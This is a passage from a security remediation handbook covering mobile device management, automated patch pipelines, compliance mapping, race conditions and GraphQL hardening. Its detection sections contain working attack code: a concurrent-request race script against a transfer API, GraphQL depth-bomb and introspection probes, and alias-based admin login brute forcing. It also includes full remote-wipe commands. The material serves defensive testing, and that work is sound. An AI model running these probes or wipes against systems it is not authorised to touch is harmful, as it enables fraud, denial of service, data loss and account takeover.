  displayName = "Android Corporate Compliance"
  passwordRequired = $true
  passwordMinimumLength = 6
  passwordMinutesOfInactivityBeforeLock = 5
  securityBlockJailbrokenDevices = $true  # Deny rooted devices
  storageRequireEncryption = $true
  securityDisableUsbDebugging = $true
}
New-MgDeviceManagementDeviceCompliancePolicy -BodyParameter $androidPolicy

# Step 3: Create configuration profiles (enforce settings)
# Enforce corporate Wi-Fi profile, VPN, email configuration
# Done via Intune Portal: Devices > Configuration profiles > Create

# Step 4: Conditional Access — block non-compliant devices from M365
# Azure AD > Security > Conditional Access > New Policy
# Conditions: Device platforms = iOS, Android
# Access controls: Require device to be marked as compliant
```

**Intune — Remote Wipe (lost/stolen/terminated employee device):**
```powershell
# Full wipe (factory reset — destroys all data)
$deviceId = (Get-IntuneManagedDevice -Filter "deviceName eq 'iPhone-JohnDoe'").id
Invoke-IntuneManagedDeviceManagedDeviceAction -ManagedDeviceId $deviceId \
  -Action "wipe" -KeepEnrollmentData $false -KeepUserData $false

# Selective wipe (removes corporate data only, leaves personal data — for BYOD)
Invoke-IntuneManagedDeviceManagedDeviceAction -ManagedDeviceId $deviceId \
  -Action "retire"  # Removes MDM enrollment and corporate data
```

**Open Source MDM — Headwind MDM (self-hosted, Android):**
```bash
# Install on Ubuntu (Docker method)
docker run -d \
  -p 8080:8080 \
  -p 8443:8443 \
  -e BASE_DOMAIN=mdm.yourdomain.com \
  -e CUSTOMER_NAME="YourOrg" \
  -v headwind_data:/opt/hmdm \
  --name headwind-mdm \
  headwindmdm/hmdm:latest

# Access admin interface: https://mdm.yourdomain.com:8443
# Default credentials: admin / admin — change immediately

# Enroll Android devices:
# 1. Download Headwind MDM agent from admin console
# 2. Install on device (requires enabling Unknown Sources for initial install)
# 3. Enter enrollment token from admin console
# 4. Device appears in Headwind dashboard
```

**MDM Policy configuration — key policies to enforce:**

| Policy | iOS | Android | Rationale |
|--------|-----|---------|-----------|
| Screen lock PIN (6-digit min) | Required | Required | First line against physical theft |
| Auto-lock timeout (≤5 min) | Required | Required | Unattended device access |
| Device encryption | iOS default | Required | Data-at-rest protection |
| Remote wipe capability | Required | Required | Lost/stolen recovery |
| Block jailbreak/root | Required | Required | Bypasses all other controls |
| Prevent USB debug | N/A | Required | Blocks ADB data extraction |
| App whitelist or blacklist | Recommended | Recommended | Prevent sideloaded malware |
| Disable sideloading | N/A | Required | Block unofficial app sources |
| Corporate VPN enforcement | Recommended | Recommended | Protect corporate traffic on untrusted Wi-Fi |
| Certificate push | Required | Required | Identity auth for Wi-Fi/VPN |
| Prevent screen capture | High security | High security | DLP for sensitive app data |

**BYOD vs Corporate Device policy framework:**

Corporate-owned devices (recommended for high-security roles):
```
- Full MDM enrollment (supervised mode on iOS, fully managed on Android)
- All policies enforced including app restrictions and GPS tracking
- IT can view installed apps inventory
- Remote wipe: full factory reset permitted
- Separation of concern: 100% corporate device, no personal use expectation
```

BYOD (bring your own device — higher risk, lower cost):
```
- MAM (Mobile Application Management) only, not full MDM enrollment
- Corporate data containerized (separate encrypted container for work apps)
- Personal apps invisible to IT — privacy preserved
- Selective wipe only: removes corporate container, leaves personal data
- Conditional Access: only Intune-wrapped apps can access corporate M365 data
- Risk acceptance: user may install malicious personal apps in personal space
- Mandatory acknowledgment: user signs BYOD acceptable use policy

Intune MAM without enrollment (for BYOD):
# Requires App Protection Policies in Intune
# Apply to: Microsoft Outlook, Teams, OneDrive, Edge
# Policy enforces: PIN for app access, copy/paste blocked between work and personal apps,
#   screen capture blocked in work apps, data transfer to personal storage blocked
```

**Network access control — block unmanaged mobile devices:**
```
Using 802.1X with certificates pushed via MDM:
1. MDM deploys device certificate to all enrolled devices
2. Wi-Fi profile uses certificate-based authentication
3. RADIUS server validates certificate against enrollment CA
4. Devices without valid certificate → isolated guest VLAN or blocked

Alternative — Conditional Access (Azure AD):
- Enforce: "Require device to be marked as compliant" on all M365 resources
- Effect: unmanaged or non-compliant mobile devices get 401 when accessing email/Teams/SharePoint
```

### Verification

```powershell
# Intune — verify compliance enforcement
Get-IntuneManagedDevice | Where-Object {$_.complianceState -eq "compliant"} | Measure-Object
# Track % compliant devices over time. Target: 100%

# Test conditional access block (attempt M365 login from unenrolled device)
# Should receive: "Your device must be managed to access this resource"

# Verify remote wipe capability (test on a retired device)
# Issue wipe command → device should factory reset within 15 minutes
# Confirm via Intune portal: device shows "Wipe pending" then disappears from inventory

# Verify encryption on Android devices
Get-IntuneManagedDevice | Where-Object {$_.operatingSystem -eq "Android"} | \
  Select-Object deviceName, isEncrypted
# Expected: isEncrypted = True for all Android devices

# Headwind MDM — verify device check-in
# Dashboard shows last connection time per device
# Policy push verification: navigate to a policy, check "Applied" status per device
```

### Tools

- **Microsoft Intune** — enterprise MDM/MAM, requires M365 Business Premium or standalone Intune license
- **Headwind MDM** — `headwind.pro` — open source, self-hosted, Android-focused
- **Jamf Pro / Jamf Now** — Apple-focused MDM (iOS, macOS), industry standard for Apple fleets
- **VMware Workspace ONE** — cross-platform MDM, strong for large heterogeneous fleets
- **Mosyle** — MDM for Apple devices, education and SMB pricing
- **SimpleMDM** — lightweight MDM, iOS/macOS focused
- **Microsoft Graph PowerShell** — `Install-Module Microsoft.Graph.Intune` — Intune API automation
- **Cisco ISE** — enterprise NAC with MDM integration for 802.1X and posture assessment

---

*End of Enterprise Addendum — Sections 71–78*

*Companion to: remediation_handbook.md*
*Version: 1.1 | 2026-03-10*

---

---

# PART SIX — AUTOMATED REMEDIATION

---

## 79. Automated Remediation Pipeline

### What it is

An automated remediation engine is the defensive counterpart to your scanner. Where the assessment tool finds vulnerabilities, your remediation pipeline patches them — automatically. It reads SARIF output from the scanner, maps each finding to a remedy chain, applies the fix via SSH, database, code patching, or web admin API, then verifies the fix stuck.

A well-designed pipeline covers at least 16 vulnerability chain types, each with its own remedy module:

| Chain | What it fixes |
|-------|---------------|
| injection | SQLi, CMDi, SSTI, XXE, XSS, NoSQL injection, second-order SQLi |
| authz | IDOR, broken access control, mass assignment, parameter pollution |
| headers | Missing security headers, CORS misconfiguration |
| auth | Weak credentials, missing rate limits, session fixation, JWT `none` alg |
| info_disc | Exposed `.env`, debug mode, stack traces |
| ssrf | Server-side request forgery |
| file | Upload bypass, path traversal, zip slip |
| deser | Pickle, Java, and YAML deserialization |
| supply | Dependency confusion, missing lockfiles, unpinned versions |
| logic | Business logic flaws |
| race | Race conditions |
| graphql | Introspection exposure, DoS via depth/batching, GQL injection |
| nosql | NoSQL injection (MongoDB, etc.) |
| cors | Permissive `Access-Control-Allow-Origin` |
| path_traversal | Directory traversal, dot-dot-slash |
| mass_assignment | Unprotected model attributes on create/update |

### How it works

```
Scanner → SARIF findings → Remediation dispatcher → Remedy chain → Verify
```

**Step 1 — Ingest findings.** The remediation engine reads SARIF 2.1.0 output from your scanner. Each finding carries a `ruleId` (e.g. `B-01` for SQLi, `E-04` for CORS) that maps to a remedy chain via the dispatch table.

**Step 2 — Safe ordering.** The dispatcher sorts findings before processing: information disclosure first (safest, no schema changes), then security headers, authentication, injection, and everything else. This prevents a risky fix from breaking a downstream patch.

**Step 3 — Apply fix.** Each chain function receives the finding, an access layer, and the config. Four access methods are available:

- **SSH** — execute commands on the target host, upload patched files, restart services
- **Database** — run SQL to fix schema issues, rotate credentials, tighten permissions
- **Code** — exact string replacement, regex patching, line insertion in application source
- **Web** — POST to admin APIs, toggle config flags, submit form-based changes

**Step 4 — Verify.** After applying the fix, the chain re-tests the endpoint to confirm the vulnerability is gone. Result states: `VERIFIED`, `PARTIAL`, `FAILED`, or `SKIPPED`.

### Running it

A well-designed remediation CLI should support these modes:

```bash
# Dry run (default — shows what would change, touches nothing):
secfix --sarif findings.sarif --config secfix.yaml

# Execute mode — applies fixes:
secfix --sarif findings.sarif --config secfix.yaml --execute

# Target specific rule IDs only:
secfix --sarif findings.sarif --config secfix.yaml --only A-01,E-01,F-01

# Verify only — re-runs detection, no fixes:
secfix --sarif findings.sarif --config secfix.yaml --verify-only
```

DRY_RUN should be the default. Require an explicit `--execute` flag to apply changes. Always review dry-run output first.

### Outputs

Your remediation engine should produce three artifacts:

| Output | Purpose |
|--------|---------|
| Fix log (JSON) | Machine-readable audit trail of every fix attempt |
| Remediated SARIF | Original SARIF with verified findings suppressed |
| Remediation report | Human-readable summary with per-finding status |

### Continuous Patch/Verify Loop

For training environments or managed infrastructure, run the remediation engine continuously, tailing your scanner's output and patching targets in real time:

1. Poll for a new scan to complete
2. Read the scan's findings and extract the vulnerability type from each finding
3. Map vulnerability types to specific remediation actions via a lookup table
4. Reset the target to its fully vulnerable state (for training environments) or snapshot for rollback (for production)
5. Apply each mapped remediation
6. Verify at the application level that the fix took effect
7. Run a full verification scan against the patched instance — if patches worked, the scanner should not rediscover those vulnerability types
8. Compare pre-patch findings to post-patch findings: `eliminated` vs `still_present`
9. For training environments: reset to vulnerable state for the next attack cycle
10. Report stats: findings mapped, patched, verified, eliminated, persisting

**Target registry.** Maintain a registry of targets with their URLs, authentication tokens, and remediation lookup tables. Adding a new target should be as simple as inserting a row in the registry configuration.

### Progression Tracking

Build a progression tracker that monitors fix rates across targets and catches regressions:

- **Rolling baseline.** Maintain a 10-run history per target. After each scan, compare the current finding count against the 5-run rolling average.
- **Regression thresholds.** A >20% increase in findings should trigger a `HIGH` alert. A >40% increase should trigger `CRITICAL` and halt the loop pending investigation.
- **Zero-findings guard.** Three consecutive runs returning zero findings should raise a `HIGH` alert — this typically indicates a broken configuration or expired credentials, not a clean target.
- **Automated alerts.** Regressions should send immediate alerts to your operations channel with severity, current count, baseline average, and percentage change.
- **Regression reports.** Generate investigation checklists: check recent code changes, verify chain execution, test target health, validate lookup table keys, test authentication manually.

**Example interface:**
```python
# Record a scan run and check for regressions
run = record_run("target_name", run_num=42, target_url="http://target:8080",
                 counts={"total": 28, "critical": 3, "high": 8, "medium": 12, "low": 5})
regressions = check_regression(run)
# Empty list means clean run; non-empty triggers alerts
```

### The Full Attack-Remediate Loop

When both systems are running, the pipeline is fully autonomous:

```
Scanner attacks target → produces SARIF + finding reports
        ↓
Remediation loop reads findings → maps vulnerability type → remediation actions
        ↓
Applies fixes via control API → verification confirms fix applied
        ↓
Scanner re-scans patched target → should find fewer vulnerabilities
        ↓
Progression tracker records run → detects regressions
        ↓
Reset target → next cycle
```

No human in the loop. Runs 24/7. The same findings drive both sides: attack chains produce them, remedy chains consume them.

---

## 80. Enrichment-Driven Remediation

### What it is

Every finding your scanner produces should be enriched with structured remediation guidance before it reaches a report or your remediation engine. A well-built remediation database provides fix instructions for every vulnerability type — not generic advice, but specific commands, code, and verification steps.

### Tiered Guidance

Each vulnerability type should carry three remediation tiers:

- **Immediate (hours)** — stop the bleeding. Deploy a WAF rule, rotate compromised credentials, disable the vulnerable endpoint. What you do right now while the proper fix is being built.
- **Short-term (days)** — the proper fix. Parameterise the query, add the CSRF token, configure the header. Deployable within a sprint.
- **Long-term (weeks)** — architectural improvement. Adopt an ORM, implement a DAM, add DAST to CI/CD. Prevents the entire class of vulnerability from recurring.

Example for SQL injection:
```
Immediate:  Deploy WAF rule blocking common SQLi payloads on the affected parameter.
            Rotate all database credentials and application secrets.

Short-term: Replace all dynamic SQL with parameterised queries.
            Never concatenate user input into SQL strings.
            Apply input validation as secondary defence.

Long-term:  Adopt ORM enforcing parameterisation by default.
            Deploy database activity monitoring.
            Add SQLi-specific DAST to CI/CD pipeline.
```

### Platform-Specific Code Examples

Your remediation database should include working code fixes for common platforms. When a finding includes a `platform` field (e.g. `python`, `node`, `php`, `java`, `dotnet`), the enrichment pipeline pulls the platform-specific guidance:

- **Python** — `cursor.execute('SELECT * FROM users WHERE id = %s', (user_id,))`
- **PHP** — `$stmt = $pdo->prepare('SELECT * FROM users WHERE id = ?'); $stmt->execute([$id]);`
- **Java** — `PreparedStatement ps = conn.prepareStatement('SELECT * FROM users WHERE id = ?');`
- **Node.js** — `db.query('SELECT * FROM users WHERE id = $1', [id])`
- **.NET** — `cmd.Parameters.Add(new SqlParameter("@id", id));`

These are production-ready snippets, not pseudocode.

### Verification Steps

Every remediation record should include a verification procedure. For SQLi:
```
Re-run the original payload — it should return a generic error, not database output.
Run sqlmap against the endpoint and confirm zero injectable parameters.
```

Verification is not optional. Nothing is marked fixed without proof.

### D3FEND Defensive Technique References

Each remediation should map to one or more MITRE D3FEND technique IDs — the defensive counterpart to ATT&CK. Examples:

| Finding type | D3FEND techniques |
|-------------|-------------------|
| SQL injection | D3-IDA (Input Data Analysis), D3-ACH (Application Configuration Hardening) |
| Blind SQLi | D3-IDA, D3-NTA (Network Traffic Analysis) |
| SSRF | D3-ITF (Inbound Traffic Filtering), D3-OTF (Outbound Traffic Filtering) |
| MFA absent | D3-MFA (Multi-Factor Authentication), D3-SPP (Strong Password Policy) |

D3FEND references tell security teams not just what to fix, but which defensive capability they are implementing. Useful for mapping remediation work to security architecture diagrams.

### Authoritative References

Every finding type should link to authoritative sources:
- **OWASP Cheat Sheets** — implementation guidance per vulnerability class
- **CWE entries** — formal weakness classification
- **PortSwigger Web Security Academy** — detailed attack/defence explanations
- **NIST guidance** — where applicable for infrastructure findings
- **Vendor documentation** — framework-specific security configuration

References should be curated, not scraped. Each link should be validated as the definitive resource for that vulnerability type.

### Using Enrichment in Practice

Your enrichment pipeline should wire the remediation database into every finding. A clean API looks like this:

```python
finding = enrich({
    "type": "sqli_confirmed",
    "affected_url": "https://target.example.com/search?q=1",
    "platform": "python",
})

# Access remediation guidance:
finding["remediation"]["immediate"]       # Immediate mitigation steps
finding["remediation"]["short_term"]      # Sprint-deployable fix
finding["remediation"]["long_term"]       # Architectural improvement
finding["remediation"]["verification"]    # How to prove the fix worked
finding["remediation"]["d3fend"]          # ['D3-IDA', 'D3-ACH']
finding["remediation"]["references"]      # [OWASP, CWE, PortSwigger URLs]
finding["remediation"]["platform_note"]   # Python-specific fix code
```

Batch enrichment with automatic sorting by CVSS severity:
```python
enriched = enrich_batch([
    {"type": "sqli_confirmed"},
    {"type": "clickjacking"},
    {"type": "mfa_absent"},
])
# Returns list sorted by CVSS score descending — critical findings first
```

---

## 81. Compliance-Aware Remediation

### What it is

Every enriched finding should be automatically mapped to the compliance frameworks it violates. This is not a bolt-on checklist — it should be built into the enrichment pipeline. When your scanner finds a SQL injection, the report should not just say "fix the query." It should tell you which Essential Eight control you are failing, which NIST CSF function is impacted, which PCI DSS requirement is at risk, and whether GDPR breach notification obligations may apply.

### Supported Frameworks

A comprehensive remediation database should map findings to at least 15 frameworks with proper citation format:

| Framework | Citation format | Example |
|-----------|----------------|---------|
| ACSC Essential Eight | Control name + Maturity Level | `Patch Applications ML3` |
| NIST CSF 2.0 | Function.Category | `PR.DS-01` |
| NIST SP 800-53 rev5 | Control family + number | `SI-10` |
| ISO/IEC 27001:2022 | Annex A control | `A.8.28` |
| CIS Controls v8 | Control + Safeguard | `Control 16 / Safeguard 16.11` |
| NIS2 Directive | Article number | `Article 21(2)(e)` |
| DORA | Article number | `Article 9(2)` |
| PCI DSS v4.0 | Requirement number | `Requirement 6.2.4` |
| HIPAA | Section reference | `§164.312(e)(1)` |
| SOC 2 Type II | Trust criteria | `CC6.1` |
| CMMC | Practice ID | `SI.L2-3.14.2` |
| UK Cyber Essentials | Control area | `Secure Configuration` |
| ASD ISM | Control number | `ISM-0403` |
| OWASP ASVS v4.0 | Requirement number | `V5.3.4` |
| GDPR | Article number + PII flag | `Article 32` |

### Compliance-Driven Prioritisation

GRC teams can filter remediation by framework relevance. Your enrichment pipeline should provide an aggregation function that collects all framework failures across all findings in a scan:

```python
enriched = enrich_batch(findings)
all_failures = unique_frameworks_failed(enriched)

# Returns:
# {
#   "essential_eight": ["Application Hardening", "Patch Applications"],
#   "pci_dss": ["6.2.4", "6.5.1"],
#   "nist_csf": ["PR.DS-01", "PR.AC-07"],
#   ...
# }
```

This lets you answer questions like: "Which findings must we fix to achieve Essential Eight ML3?" or "What is our PCI DSS remediation backlog?"

### Breach Notification Triggers

When a finding carries PII risk (data extraction from a table containing personal data, exposed credentials, unencrypted PII in transit), the enrichment pipeline should set `pii_risk: true` and escalate the impact score. GDPR-mapped findings with PII risk should include a breach notification flag:

```
GDPR — Article 32 (breach notification obligations may apply)
```

This serves as an early-warning system. If your scan reveals a confirmed SQL injection that extracted rows from a users table, the report flags it as a potential notifiable breach — not just a technical finding.

### GRC Platform Export

Enriched findings should be exportable as flat records for import into ServiceNow, Vanta, Drata, MetricStream, or any GRC platform:

```python
finding = enrich({"type": "sqli_confirmed", "pii_confirmed": True})
record = to_grc_record(finding)

# Returns flat dict with fields such as:
#   risk_id, risk_statement, asset, likelihood, impact,
#   inherent_risk, inherent_rating, risk_score, risk_rating,
#   control_gap, framework_refs, cwe, cve_ids, owasp_2025,
#   attack_technique, pii_risk, vendor_risk, evidence,
#   remediation, retest_required, source
```

The `framework_refs` field should concatenate all applicable controls in a single string: `ACSC Essential Eight: Application Hardening | NIST CSF 2.0: PR.DS-01 | PCI DSS v4.0: 6.2.4 | ...`

### Human-Readable Compliance Report

Your enrichment pipeline should produce a readable compliance block for each finding:

```
This finding constitutes a failure against the following controls:
  - ACSC Essential Eight — Application Hardening (ML3 requirement)
  - NIST CSF 2.0 — PR.DS-01
  - NIST SP 800-53 rev5 — SI-10
  - ISO/IEC 27001:2022 — A.8.28
  - PCI DSS v4.0 — Requirement 6.2.4
  - HIPAA — §164.312(e)(1)
  - GDPR — Article 32 (breach notification obligations may apply)
```

Include this block in every finding's report output. Auditors get control references without chasing them down.

---

## 82. Race Condition / TOCTOU Vulnerabilities (Advanced)

### What it is

Time-of-Check to Time-of-Use (TOCTOU) vulnerabilities are a class of race condition where a resource's state is checked (validated) in one step and used (acted upon) in a later step, with a window between the two where another process can alter the state. This extends beyond the basic "send 20 concurrent requests" scenario covered in Section 15 — TOCTOU affects file operations, permission checks, financial transactions, and any multi-step workflow where state can drift between steps.

### Impact

Double-spend and double-redeem attacks. File system races (symlink attacks — check file permissions, attacker swaps symlink, write lands on privileged file). Permission escalation via concurrent role modification. Inventory overselling. Token reuse after revocation check. Database constraint bypass through interleaved transactions. In financial systems, TOCTOU can cause real monetary loss.

### Detection

```bash
# 1. Turbo Intruder — last-byte synchronization for tight race windows
# In Burp Suite: Extensions > Turbo Intruder > race1.py template
# Sends N requests with bodies held back, then releases all final bytes simultaneously

# 2. Python — asyncio-based concurrent exploit (tighter than threading)
import asyncio
import aiohttp

async def race_request(session, url, payload, headers):
    async with session.post(url, json=payload, headers=headers) as resp:
        return resp.status, await resp.json()

async def exploit():
    connector = aiohttp.TCPConnector(limit=0)
    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = [
            race_request(session, 'https://target.com/api/transfer',
                        {'from': 'A', 'to': 'B', 'amount': 100},
                        {'Authorization': 'Bearer ...'})
            for _ in range(50)
        ]
        results = await asyncio.gather(*tasks)
        # Count successful transfers — should be 1, if >1 race condition exists
        successes = [r for r in results if r[0] == 200]
        print(f"Successful transfers: {len(successes)}")

asyncio.run(exploit())
```

```bash
# 3. File system TOCTOU detection (Linux)
# Monitor file operations for check-then-use patterns
strace -e trace=access,open,stat,lstat -f -p <PID> 2>&1 | \
  grep -E "(access|stat).*followed by.*(open|write)"

# 4. Static analysis — look for TOCTOU patterns
# Python: os.path.exists() followed by open()
# C: access() followed by open()
# Any: if-check on DB row followed by separate UPDATE
```

### Remediation

**Idempotency keys (API-level — prevents duplicate processing):**

```python
# Python / FastAPI — idempotency key middleware
import hashlib
from fastapi import FastAPI, Request, HTTPException
from redis import Redis

app = FastAPI()
redis = Redis()

@app.middleware("http")
async def idempotency_middleware(request: Request, call_next):
    if request.method in ("POST", "PUT", "PATCH"):
        idem_key = request.headers.get("Idempotency-Key")
        if idem_key:
            cache_key = f"idem:{idem_key}"
            cached = redis.get(cache_key)
            if cached:
                # Return cached response — prevents duplicate processing
                return JSONResponse(content=json.loads(cached))
            # Process request, cache response
            response = await call_next(request)
            body = b"".join([chunk async for chunk in response.body_iterator])
            redis.setex(cache_key, 3600, body)  # TTL 1 hour
            return Response(content=body, status_code=response.status_code,
                          headers=dict(response.headers))
    return await call_next(request)
```

```javascript
// Node.js / Express — idempotency key middleware
const Redis = require('ioredis');
const redis = new Redis();

function idempotency(req, res, next) {
    const key = req.headers['idempotency-key'];
    if (!key || req.method === 'GET') return next();

    const cacheKey = `idem:${key}`;
    redis.get(cacheKey).then(cached => {
        if (cached) {
            const { status, body } = JSON.parse(cached);
            return res.status(status).json(body);
        }
        // Monkey-patch res.json to cache the response
        const origJson = res.json.bind(res);
        res.json = (body) => {
            redis.setex(cacheKey, 3600, JSON.stringify({
                status: res.statusCode, body
            }));
            return origJson(body);
        };
        next();
    });
}

app.use(idempotency);
```

**Serializable transaction isolation (database-level):**

```python
# SQLAlchemy — serializable isolation prevents phantom reads
from sqlalchemy import create_engine, text
from sqlalchemy.orm import Session

engine = create_engine("postgresql://...",
                       execution_options={"isolation_level": "SERIALIZABLE"})

def transfer_funds(from_id, to_id, amount):
    with Session(engine) as session:
        try:
            with session.begin():
                # Under SERIALIZABLE, concurrent conflicting transactions
                # will abort with a serialization failure
                sender = session.execute(
                    text("SELECT balance FROM accounts WHERE id = :id FOR UPDATE"),
                    {"id": from_id}
                ).scalar()
                if sender < amount:
                    raise ValueError("Insufficient funds")
                session.execute(
                    text("UPDATE accounts SET balance = balance - :amt WHERE id = :id"),
                    {"amt": amount, "id": from_id}
                )
                session.execute(
                    text("UPDATE accounts SET balance = balance + :amt WHERE id = :id"),
                    {"amt": amount, "id": to_id}
                )
        except Exception as e:
            if "serialization" in str(e).lower():
                # Retry on serialization failure (expected under contention)
                return transfer_funds(from_id, to_id, amount)
            raise
```

```java
// Java / Spring — serializable isolation on transactional method
import org.springframework.transaction.annotation.Isolation;
import org.springframework.transaction.annotation.Transactional;

@Service
public class TransferService {

    @Transactional(isolation = Isolation.SERIALIZABLE)
    public void transfer(Long fromId, Long toId, BigDecimal amount) {
        Account sender = accountRepo.findByIdForUpdate(fromId);
        if (sender.getBalance().compareTo(amount) < 0) {
            throw new InsufficientFundsException();
        }
        sender.setBalance(sender.getBalance().subtract(amount));
        Account receiver = accountRepo.findByIdForUpdate(toId);
        receiver.setBalance(receiver.getBalance().add(amount));
        accountRepo.save(sender);
        accountRepo.save(receiver);
    }
}
```

```go
// Go — atomic compare-and-swap pattern for in-memory races
import "sync/atomic"

type Counter struct {
    value int64
}

func (c *Counter) IncrementIfBelow(limit int64) bool {
    for {
        current := atomic.LoadInt64(&c.value)
        if current >= limit {
            return false // already at limit
        }
        // Atomically swap only if value hasn't changed
        if atomic.CompareAndSwapInt64(&c.value, current, current+1) {
            return true
        }
        // CAS failed — another goroutine changed value, retry
    }
}
```

**File system TOCTOU prevention:**

```python
# BAD — TOCTOU vulnerable
import os
if os.path.exists(filepath):     # check
    with open(filepath) as f:    # use — attacker can swap file between check and use
        data = f.read()

# GOOD — open first, then check properties on the file descriptor
import os
try:
    fd = os.open(filepath, os.O_RDONLY | os.O_NOFOLLOW)  # O_NOFOLLOW prevents symlink attacks
    stat = os.fstat(fd)  # stat the fd, not the path
    if stat.st_uid != expected_uid:
        os.close(fd)
        raise PermissionError("File ownership changed")
    with os.fdopen(fd, 'r') as f:
        data = f.read()
except FileNotFoundError:
    pass
```

### Verification

```bash
# 1. Send 50 concurrent transfer requests for the same funds
#    Expected: exactly 1 succeeds, 49 fail with insufficient funds or conflict

# 2. Verify idempotency: send same request with same Idempotency-Key 10 times
#    Expected: all 10 return identical response, side effect occurs exactly once

# 3. Database verification:
#    SELECT SUM(balance) FROM accounts;
#    -- Total should remain constant after concurrent transfer attempts

# 4. File race test: create a race between symlink swap and file write
#    Under remediated code, O_NOFOLLOW should cause the write to fail
```

### Related Compliance Frameworks

| Framework | Control | Relevance |
|-----------|---------|-----------|
| OWASP ASVS v4.0 | V11.1.7 | Anti-automation / race condition controls |
| NIST SP 800-53 rev5 | SI-16 | Memory protection (extends to state integrity) |
| PCI DSS v4.0 | Requirement 6.2.4 | Secure coding — logic vulnerabilities |
| CIS Controls v8 | Control 16 / Safeguard 16.12 | Application software security |
| ISO/IEC 27001:2022 | A.8.26 | Application security requirements |

---

## 83. GraphQL Security (Comprehensive)

### What it is

GraphQL replaces fixed REST endpoints with a flexible query language, shifting attack surface from endpoint enumeration to schema exploitation. This section expands on Section 18 with framework-specific hardening for Apollo Server, Strawberry (Python), and graphql-java, covering: introspection exposure, query depth and complexity bombs, batching abuse for brute force and data exfiltration, persisted query bypass, field-level authorization failures, and subscription abuse.

### Impact

Full schema disclosure via introspection enables targeted attacks. Deeply nested or aliased queries cause exponential resolver execution (DoS). Batched mutations bypass rate limiting (100 login attempts in one HTTP request). Missing field-level authorization creates IDOR-equivalent data leaks across every type in the schema. Subscription endpoints can be abused as real-time data exfiltration channels.

### Detection

```bash
# 1. Introspection probe
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { queryType { name } mutationType { name } types { name fields { name type { name } } } } }"}' \
  | jq '.data.__schema.types | length'
# If returns type count — introspection is open

# 2. Query depth bomb
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ a: user(id:1) { friends { friends { friends { friends { friends { friends { friends { friends { friends { friends { id } } } } } } } } } } } }"}'
# Server timeout or OOM = no depth limiting

# 3. Alias-based batching (bypasses naive batch detection)
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ a:login(user:\"admin\",pass:\"pass1\") { token } b:login(user:\"admin\",pass:\"pass2\") { token } c:login(user:\"admin\",pass:\"pass3\") { token } }"}'
# Multiple operations in single query via aliases

# 4. Field suggestion extraction (even with introspection disabled)
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ usre { id } }"}' 2>&1
# Error message "Did you mean 'user'?" leaks field names
```

### Remediation

**Apollo Server (Node.js / TypeScript):**

```typescript
// apollo-server v4 — comprehensive hardening
import { ApolloServer } from '@apollo/server';
import { expressMiddleware } from '@apollo/server/express4';
import { ApolloServerPluginLandingPageDisabled } from '@apollo/server/plugin/disabled';
import depthLimit from 'graphql-depth-limit';
import { createComplexityLimitRule } from 'graphql-validation-complexity';

const server = new ApolloServer({
    typeDefs,
    resolvers,

    // 1. Disable introspection in production
    introspection: process.env.NODE_ENV !== 'production',

    // 2. Depth and complexity limits
    validationRules: [
        depthLimit(7),  // max query depth
        createComplexityLimitRule(1000, {
            scalarCost: 1,
            objectCost: 5,
            listFactor: 10,  // lists multiply cost
        }),
    ],

    // 3. Disable landing page in production
    plugins: process.env.NODE_ENV === 'production'
        ? [ApolloServerPluginLandingPageDisabled()]
        : [],

    // 4. Disable field suggestions (prevents schema probing)
    includeStacktraceInErrorResponses: false,
    formatError: (formattedError) => {
        // Strip "Did you mean ...?" suggestions
        if (formattedError.message?.includes('Did you mean')) {
            return { message: 'Invalid field', extensions: { code: 'BAD_USER_INPUT' } };
        }
        return formattedError;
    },
});

// 5. Reject array-based batching at middleware level
app.use('/graphql', (req, res, next) => {
    if (Array.isArray(req.body)) {
        return res.status(400).json({ error: 'Query batching is disabled' });
    }
    // 6. Reject alias abuse — limit aliases per query
    const query = req.body?.query || '';
    const aliasCount = (query.match(/\w+\s*:/g) || []).length;
    if (aliasCount > 10) {
        return res.status(400).json({ error: 'Too many aliases' });
    }
    next();
}, expressMiddleware(server));

// 7. Field-level authorization in resolvers
const resolvers = {
    Query: {
        user: async (_, { id }, context) => {
            // Every resolver checks auth — never trust schema-level alone
            if (!context.user) throw new AuthenticationError('Not authenticated');
            const user = await User.findById(id);
            // Object-level authorization
            if (user.id !== context.user.id && !context.user.isAdmin) {
                throw new ForbiddenError('Not authorized to view this user');
            }
            return user;
        },
    },
    User: {
        email: (parent, _, context) => {
            // Field-level authorization — email only visible to self or admin
            if (parent.id !== context.user?.id && !context.user?.isAdmin) {
                return null;  // or throw
            }
            return parent.email;
        },
        ssn: () => {
            throw new ForbiddenError('Field access denied');
        },
    },
};
```

**Strawberry (Python):**

```python
# Strawberry GraphQL — comprehensive hardening
import strawberry
from strawberry.extensions import QueryDepthLimiter
from strawberry.permission import BasePermission
from strawberry.types import Info
from typing import Optional
import re

# 1. Custom permission classes for field-level auth
class IsAuthenticated(BasePermission):
    message = "Not authenticated"

    def has_permission(self, source, info: Info, **kwargs) -> bool:
        return info.context.get("user") is not None

class IsOwnerOrAdmin(BasePermission):
    message = "Not authorized"

    def has_permission(self, source, info: Info, **kwargs) -> bool:
        user = info.context.get("user")
        if not user:
            return False
        # source is the parent object being resolved
        if hasattr(source, 'id') and source.id == user.id:
            return True
        return user.is_admin

# 2. Schema with field-level permissions
@strawberry.type
class User:
    id: int
    username: str

    @strawberry.field(permission_classes=[IsOwnerOrAdmin])
    def email(self) -> str:
        return self._email

    @strawberry.field(permission_classes=[IsOwnerOrAdmin])
    def phone(self) -> Optional[str]:
        return self._phone

@strawberry.type
class Query:
    @strawberry.field(permission_classes=[IsAuthenticated])
    def user(self, id: int, info: Info) -> User:
        user = get_user_by_id(id)
        # Object-level auth check
        requester = info.context["user"]
        if user.id != requester.id and not requester.is_admin:
            raise PermissionError("Not authorized")
        return user

# 3. Schema with extensions
schema = strawberry.Schema(
    query=Query,
    extensions=[
        QueryDepthLimiter(max_depth=7),
    ],
)

# 4. Disable introspection in production
from strawberry.extensions import DisableValidation

class DisableIntrospection(strawberry.extensions.SchemaExtension):
    def on_operation(self):
        # Block introspection queries in production
        query = self.execution_context.query or ""
        if "__schema" in query or "__type" in query:
            if not self.execution_context.context.get("is_dev"):
                raise Exception("Introspection is disabled")
        yield

schema = strawberry.Schema(
    query=Query,
    extensions=[
